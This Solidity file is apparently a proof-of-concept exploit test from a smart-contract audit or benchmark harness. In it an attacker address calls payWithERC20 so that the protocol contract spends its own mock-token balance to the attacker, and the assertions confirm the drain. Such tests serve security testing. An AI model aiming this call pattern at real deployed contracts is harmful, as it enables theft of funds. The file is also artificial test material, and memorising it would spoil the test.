// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_406_L02_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xBEEF);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        // Put tokens into the protocol contract itself
        mockToken.mint(address(blueprint), 100e18);

        uint256 beforeBal = mockToken.balanceOf(attacker);

        vm.prank(attacker);
        (bool ok,) = address(blueprint).call(
            abi.encodeWithSignature(
                "payWithERC20(address,uint256,address,address)",
                address(mockToken),
                100e18,
                address(blueprint),
                attacker
            )
        );

        // If the vulnerability existed, the contract would spend its own balance
        assertTrue(ok, "payWithERC20 from contract should succeed if vulnerable");
        assertTrue(mockToken.balanceOf(attacker) > beforeBal, "attacker did not gain tokens");
    }
}
